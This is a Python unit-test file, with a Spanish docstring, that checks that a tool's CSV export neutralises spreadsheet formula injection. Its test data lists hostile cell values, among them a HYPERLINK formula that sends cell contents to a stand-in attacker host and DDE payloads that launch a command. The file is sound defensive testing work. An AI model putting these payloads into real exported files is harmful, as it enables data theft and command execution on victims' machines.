"""Regresión de seguridad v1.0.1: inyección de fórmulas en la exportación CSV.

Ejecutar: python -B -m unittest discover -s tests -v
"""
from __future__ import annotations

import csv
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import main as ld  # noqa: E402

HOSTILE = [
    '=HYPERLINK("http://attacker.test/?"&A2,"Ver")',
    "=cmd|' /C calc'!A0",
    "+1+1",
    "-2+3",
    "@SUM(1,1)",
    "\t=1+1",
    "＝1+1",
    "   =1+1",
    "  +cmd|' /C calc'!A0",
]


class CsvFormulaInjectionTests(unittest.TestCase):
    def test_formula_prefixes_are_neutralized(self):
        for value in HOSTILE:
            with self.subTest(value=value):
                self.assertEqual(ld.spreadsheet_safe(value), "'" + value)

    def test_plain_values_are_unchanged(self):
        for value in ("Admin Portal Login", "https://t.example/login", 200, None, ""):
            self.assertEqual(ld.spreadsheet_safe(value), value)

    def test_leading_whitespace_formula_is_neutralized(self):
        # LibreOffice trims leading spaces before parsing, so " =1+1" would still
        # evaluate. The payload must be prefixed despite the leading whitespace.
        for value in ("   =1+1", "  +cmd|' /C calc'!A0", " \t@SUM(1,1)"):
            with self.subTest(value=value):
                self.assertEqual(ld.spreadsheet_safe(value), "'" + value)

    def test_export_writes_no_formula_cell(self):
        rows = [{"target": "https://t.example", "url": "https://t.example/login", "status_code": 200,
                 "title": title, "reason": title, "final_url": "https://t.example/login"} for title in HOSTILE]
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "out.csv"
            ld.write_results_csv(path, rows)
            with open(path, encoding="utf-8-sig", newline="") as handle:
                cells = [cell for row in csv.reader(handle) for cell in row]
        self.assertTrue(cells)
        self.assertFalse([cell for cell in cells if cell.startswith(ld.FORMULA_PREFIXES)], cells)
        self.assertIn("200", cells)


if __name__ == "__main__":
    unittest.main()
